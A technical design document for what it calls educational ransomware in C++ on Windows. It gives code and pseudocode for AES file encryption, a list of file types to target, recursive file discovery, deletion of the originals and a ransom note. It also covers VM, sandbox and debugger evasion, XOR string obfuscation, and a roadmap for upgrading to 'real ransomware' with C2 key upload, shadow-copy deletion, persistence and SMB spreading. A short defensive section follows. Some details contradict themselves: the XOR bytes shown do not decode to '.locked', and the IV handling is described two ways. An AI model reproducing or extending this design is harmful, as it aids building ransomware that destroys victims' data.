# Technical Analysis - Educational Ransomware

This document provides a deep technical analysis of the educational ransomware implementation.

## Architecture Overview

```
┌─────────────────────────────────────────────────────────┐
│                    Encryptor Module                     │
├─────────────────────────────────────────────────────────┤
│  1. Anti-Detection Layer                                │
│     - VM Detection                                      │
│     - Sandbox Detection                                 │
│     - Debugger Detection                                │
│     - Delayed Execution                                 │
├─────────────────────────────────────────────────────────┤
│  2. Key Generation                                      │
│     - Generate 256-bit AES Key                          │
│     - Generate 128-bit IV                               │
│     - Create Encryption Code (Base64)                   │
├─────────────────────────────────────────────────────────┤
│  3. File Discovery                                      │
│     - Enumerate User Directories                        │
│     - Recursive File Search                             │
│     - Extension Filtering                               │
├─────────────────────────────────────────────────────────┤
│  4. Encryption Engine                                   │
│     - AES-256-CBC Encryption                            │
│     - File Renaming (.locked)                           │
│     - Original File Deletion                            │
├─────────────────────────────────────────────────────────┤
│  5. Ransom Note Generation                              │
│     - Create Note on Desktop                            │
│     - Include Encryption Code                           │
│     - Display Instructions                              │
└─────────────────────────────────────────────────────────┘

┌─────────────────────────────────────────────────────────┐
│                    Decryptor Module                     │
├─────────────────────────────────────────────────────────┤
│  1. Code Validation                                     │
│     - Parse Encryption Code                             │
│     - Extract AES Key and IV                            │
│     - Validate Format                                   │
├─────────────────────────────────────────────────────────┤
│  2. File Discovery                                      │
│     - Find .locked Files                                │
│     - Enumerate Directories                             │
├─────────────────────────────────────────────────────────┤
│  3. Decryption Engine                                   │
│     - AES-256-CBC Decryption                            │
│     - File Restoration                                  │
│     - Encrypted File Deletion                           │
├─────────────────────────────────────────────────────────┤
│  4. Cleanup                                             │
│     - Remove Ransom Note                                │
│     - Verify Integrity                                  │
└─────────────────────────────────────────────────────────┘
```

## Cryptographic Implementation

### AES-256 Encryption

**Algorithm**: AES (Advanced Encryption Standard)
**Mode**: CBC (Cipher Block Chaining)
**Key Size**: 256 bits (32 bytes)
**IV Size**: 128 bits (16 bytes)
**Block Size**: 128 bits (16 bytes)

```
Encryption Process:
1. Generate random 256-bit key using CryptGenRandom
2. Generate random 128-bit IV
3. For each file:
   a. Read file content into memory
   b. Encrypt with AES-256-CBC
   c. Write ciphertext to new file with .locked extension
   d. Securely delete original file
```

### Key Management

```
Key Structure:
┌──────────────────┬──────────────┐
│   AES Key (32B)  │   IV (16B)   │
└──────────────────┴──────────────┘
        ↓                ↓
    Base64 Encode (Total: 48 bytes → ~64 chars)
        ↓
  Encryption Code (shown to victim)
```

**Advantages of this approach**:
- Simple key management
- No need for C&C server
- Offline operation
- Each victim has unique key

**Disadvantages**:
- Key is recoverable if encryption code is leaked
- No RSA layer (simplified for education)
- Decryptor can work without operator

### Windows CryptoAPI Usage

```cpp
// Acquire cryptographic context
CryptAcquireContextW(&hProv, 0, 0, PROV_RSA_AES, 
                     CRYPT_VERIFYCONTEXT | CRYPT_SILENT);

// Generate random bytes
CryptGenRandom(hProv, length, buffer);

// Create hash for key derivation
CryptCreateHash(hProv, CALG_SHA_256, 0, 0, &hHash);
CryptHashData(hHash, key, 32, 0);

// Derive AES key
CryptDeriveKey(hProv, CALG_AES_256, hHash, 0, &hKey);

// Set IV
CryptSetKeyParam(hKey, KP_IV, iv, 0);

// Encrypt data
CryptEncrypt(hKey, 0, TRUE, 0, data, &dataLen, bufferLen);
```

## File Operations

### Target Selection

```cpp
// Target extensions
std::vector<std::string> extensions = {
    // Documents
    ".txt", ".doc", ".docx", ".pdf", ".xls", ".xlsx", ".ppt", ".pptx",
    
    // Images
    ".jpg", ".jpeg", ".png", ".gif", ".bmp", ".svg",
    
    // Videos
    ".mp4", ".avi", ".mkv", ".mov",
    
    // Archives
    ".zip", ".rar", ".7z",
    
    // Code
    ".cpp", ".h", ".py", ".js", ".html", ".css",
    
    // Data
    ".sql", ".xml", ".json"
};
```

### Directory Traversal

```cpp
void findFiles(directory, extensions, files) {
    HANDLE hFind = FindFirstFileA(directory + "\\*");
    
    while (FindNextFileA(hFind, &findData)) {
        if (is_directory) {
            findFiles(subdir, extensions, files);  // Recurse
        } else if (matches_extension) {
            files.push_back(fullpath);
        }
    }
    
    FindClose(hFind);
}
```

### Secure File Deletion

```cpp
// Simple deletion (current implementation)
DeleteFileA(filepath);

// Better approach (overwrite then delete)
void secureDelete(filepath) {
    // Open file
    HANDLE hFile = CreateFile(filepath, GENERIC_WRITE, ...);
    
    // Overwrite with random data
    std::vector<unsigned char> random(filesize);
    CryptGenRandom(hProv, filesize, random.data());
    WriteFile(hFile, random.data(), filesize, ...);
    
    // Close and delete
    CloseHandle(hFile);
    DeleteFileA(filepath);
}
```

## Anti-Detection Mechanisms

### Virtual Machine Detection

```cpp
bool isVirtualMachine() {
    // Check registry for VM artifacts
    HKEY hKey;
    RegOpenKeyEx(HKLM, "SYSTEM\\...\\Disk\\Enum", ...);
    
    char data[1024];
    RegQueryValueEx(hKey, "0", ..., data, ...);
    
    // Check for VM strings
    if (contains(data, "vbox") ||
        contains(data, "vmware") ||
        contains(data, "qemu") ||
        contains(data, "virtual")) {
        return true;
    }
    
    return false;
}
```

### Sandbox Detection

```cpp
bool isSandbox() {
    // Check system uptime
    DWORD uptime = GetTickCount();
    if (uptime < 600000) {  // < 10 minutes
        return true;
    }
    
    // Check available RAM
    MEMORYSTATUSEX memInfo;
    GlobalMemoryStatusEx(&memInfo);
    
    DWORDLONG totalRAM = memInfo.ullTotalPhys / (1024 * 1024);
    if (totalRAM < 2048) {  // < 2GB
        return true;
    }
    
    return false;
}
```

### String Obfuscation

```cpp
// XOR obfuscation
std::string deobfuscate(const char* data, size_t len) {
    std::string result(data, len);
    for (size_t i = 0; i < len; i++) {
        result[i] ^= 0xAA;  // XOR key
    }
    return result;
}

// Example: ".locked" stored as XOR-encrypted
const char enc[] = {0x8E, 0xCE, 0xC6, 0xC8, 0xC2, 0xC4, 0xCE};
std::string extension = deobfuscate(enc, 7);  // ".locked"
```

### Debugger Detection

```cpp
bool isDebuggerPresent() {
    // Windows API
    return IsDebuggerPresent() != 0;
}

// Advanced checks (not implemented)
bool checkRemoteDebugger() {
    BOOL isDebuggerPresent = FALSE;
    CheckRemoteDebuggerPresent(GetCurrentProcess(), &isDebuggerPresent);
    return isDebuggerPresent;
}

bool checkNtGlobalFlag() {
    // Check PEB->NtGlobalFlag
    // Debuggers set this flag
}
```

## Execution Flow

### Encryptor Flow

```
┌─────────────────┐
│  Start Program  │
└────────┬────────┘
         │
         ▼
┌─────────────────┐
│ Show Warning &  │
│ Get Confirmation│
└────────┬────────┘
         │
         ▼
┌─────────────────┐
│  Anti-Detection │
│     Checks      │
└────────┬────────┘
         │
         ▼
    ┌────────┐
    │VM/Debug│
    │Detected│
    └───┬────┘
        │ Yes → Exit
        │
        │ No
        ▼
┌─────────────────┐
│ Generate Random │
│  Key & IV       │
└────────┬────────┘
         │
         ▼
┌─────────────────┐
│ Create Encrypt  │
│  Code (Base64)  │
└────────┬────────┘
         │
         ▼
┌─────────────────┐
│ Enumerate User  │
│   Directories   │
└────────┬────────┘
         │
         ▼
┌─────────────────┐
│ Find All Target │
│      Files      │
└────────┬────────┘
         │
         ▼
┌─────────────────┐
│  For Each File: │
│  - Read         │
│  - Encrypt      │
│  - Write .locked│
│  - Delete orig  │
└────────┬────────┘
         │
         ▼
┌─────────────────┐
│ Create Ransom   │
│  Note on Desktop│
└────────┬────────┘
         │
         ▼
┌─────────────────┐
│  Show Summary   │
│  & Exit         │
└─────────────────┘
```

### Decryptor Flow

```
┌─────────────────┐
│  Start Program  │
└────────┬────────┘
         │
         ▼
┌─────────────────┐
│ Get Encryption  │
│  Code (input)   │
└────────┬────────┘
         │
         ▼
┌─────────────────┐
│ Base64 Decode   │
│  Encryption Code│
└────────┬────────┘
         │
         ▼
┌─────────────────┐
│ Extract Key & IV│
│  (48 bytes)     │
└────────┬────────┘
         │
         ▼
    ┌────────┐
    │ Valid? │
    └───┬────┘
        │ No → Show Error & Exit
        │
        │ Yes
        ▼
┌─────────────────┐
│ Find All .locked│
│      Files      │
└────────┬────────┘
         │
         ▼
┌─────────────────┐
│  For Each File: │
│  - Read         │
│  - Decrypt      │
│  - Write orig   │
│  - Delete .locked│
└────────┬────────┘
         │
         ▼
┌─────────────────┐
│ Delete Ransom   │
│      Note       │
└────────┬────────┘
         │
         ▼
┌─────────────────┐
│  Show Summary   │
│  & Exit         │
└─────────────────┘
```

## Performance Analysis

### Time Complexity

```
File Encryption:
- Read file: O(n) where n = file size
- Encrypt: O(n) 
- Write file: O(n)
- Total per file: O(n)

Total encryption: O(m * n_avg)
where m = number of files, n_avg = average file size
```

### Space Complexity

```
Memory Usage:
- Per file: ~2x file size (plaintext + ciphertext)
- Key material: 48 bytes
- File paths: ~500 bytes per file
- Total: O(largest_file_size)
```

### Optimizations

```cpp
// Current: Load entire file into memory
std::vector<unsigned char> plaintext;
readFile(path, plaintext);
encrypt(plaintext, ciphertext);
writeFile(path, ciphertext);

// Better: Stream processing for large files
void encryptLargeFile(input, output, key, iv) {
    const size_t CHUNK_SIZE = 1024 * 1024;  // 1MB chunks
    
    while (hasMoreData) {
        chunk = readChunk(input, CHUNK_SIZE);
        encrypted = encryptChunk(chunk, key, iv);
        writeChunk(output, encrypted);
    }
}
```

## Security Analysis

### Strengths

1. **Strong Encryption**: AES-256 is cryptographically secure
2. **Random Keys**: Each infection uses unique key
3. **No Key Reuse**: IV is random for each file
4. **Offline Operation**: No network dependency
5. **Simple Design**: Fewer attack vectors

### Weaknesses

1. **Key Storage**: Encryption code is plaintext in ransom note
2. **No RSA Layer**: Decryptor doesn't need operator's private key
3. **Memory Resident**: Keys exist in memory during execution
4. **Predictable Behavior**: Static file enumeration
5. **Simple Evasion**: Can be detected by behavioral analysis

### Improvements for Real Ransomware

```cpp
// 1. Add RSA layer
generateRSAKeyPair(public, private);  // Operator keeps private
generateAESKey(aes_key);
encryptFiles(aes_key);
encryptedKey = rsaEncrypt(aes_key, public);
sendToC2(encryptedKey);  // Operator decrypts with private key

// 2. Secure key handling
secureZeroMemory(key, 32);  // Clear keys after use
VirtualLock(key, 32);  // Lock memory to prevent paging

// 3. Anti-forensics
overwriteFile(original, random_data, 3);  // 3-pass wipe
deleteVolumeShadowCopies();  // Prevent restore

// 4. Persistence
addToStartup();
createScheduledTask();

// 5. Lateral movement
enumerateNetworkShares();
spreadViaSMB();
```

## Comparison with Real Ransomware

### WannaCry

| Feature | This Project | WannaCry |
|---------|-------------|----------|
| Encryption | AES-256 | AES-128 |
| Key Management | Plaintext code | RSA-2048 |
| Propagation | None | EternalBlue |
| Persistence | None | Service |
| Kill Switch | None | Domain check |
| Payment | None | Bitcoin |
| C&C | None | Tor hidden service |

### Improvements Needed to Match

```
1. Network propagation (worm capability)
2. Exploit vulnerabilities (EternalBlue, etc.)
3. RSA key exchange with C&C
4. Bitcoin payment integration
5. Tor communication
6. Kill switch/domain checking
7. Service installation
8. Privilege escalation
9. Anti-analysis (more advanced)
10. Code obfuscation (packing)
```

## Defense Mechanisms

### Detection Signatures

```
Behavioral:
- Rapid file modifications
- Creation of many .locked files
- Ransom note on desktop
- Mass file renaming
- High entropy in files

API Calls:
- CryptGenRandom (key generation)
- CryptEncrypt (encryption)
- FindFirstFile/FindNextFile (enumeration)
- DeleteFile (original files)
- CreateFile/WriteFile (.locked files)

Heuristics:
- Low uptime process encrypting files
- Unknown process accessing many files
- Files increasing in entropy
- Suspicious string patterns
```

### Prevention

```
1. Application Whitelisting
   - Only allow signed executables
   - Block unknown programs

2. Behavioral Monitoring
   - Watch for mass file operations
   - Alert on rapid modifications
   - Monitor entropy changes

3. File System Protection
   - Controlled folder access (Windows)
   - Prevent unauthorized modifications
   - Real-time backup

4. Network Segmentation
   - Limit lateral movement
   - Isolate infected systems

5. User Education
   - Don't run unknown executables
   - Verify email attachments
   - Report suspicious activity
```

## Conclusion

This implementation demonstrates:
- Core ransomware concepts
- Windows API usage
- Cryptographic operations
- Anti-detection techniques
- File system manipulation

However, it lacks:
- Advanced evasion
- Network capabilities
- Proper key management
- Payment infrastructure
- Professional-grade obfuscation

This gap makes it suitable for education while preventing misuse.

## References

- Microsoft CryptoAPI: https://docs.microsoft.com/en-us/windows/win32/api/bcrypt/
- AES Specification: https://csrc.nist.gov/publications/detail/fips/197/final
- Windows File I/O: https://docs.microsoft.com/en-us/windows/win32/fileio/
- Ransomware Analysis: https://www.fireeye.com/blog/threat-research/
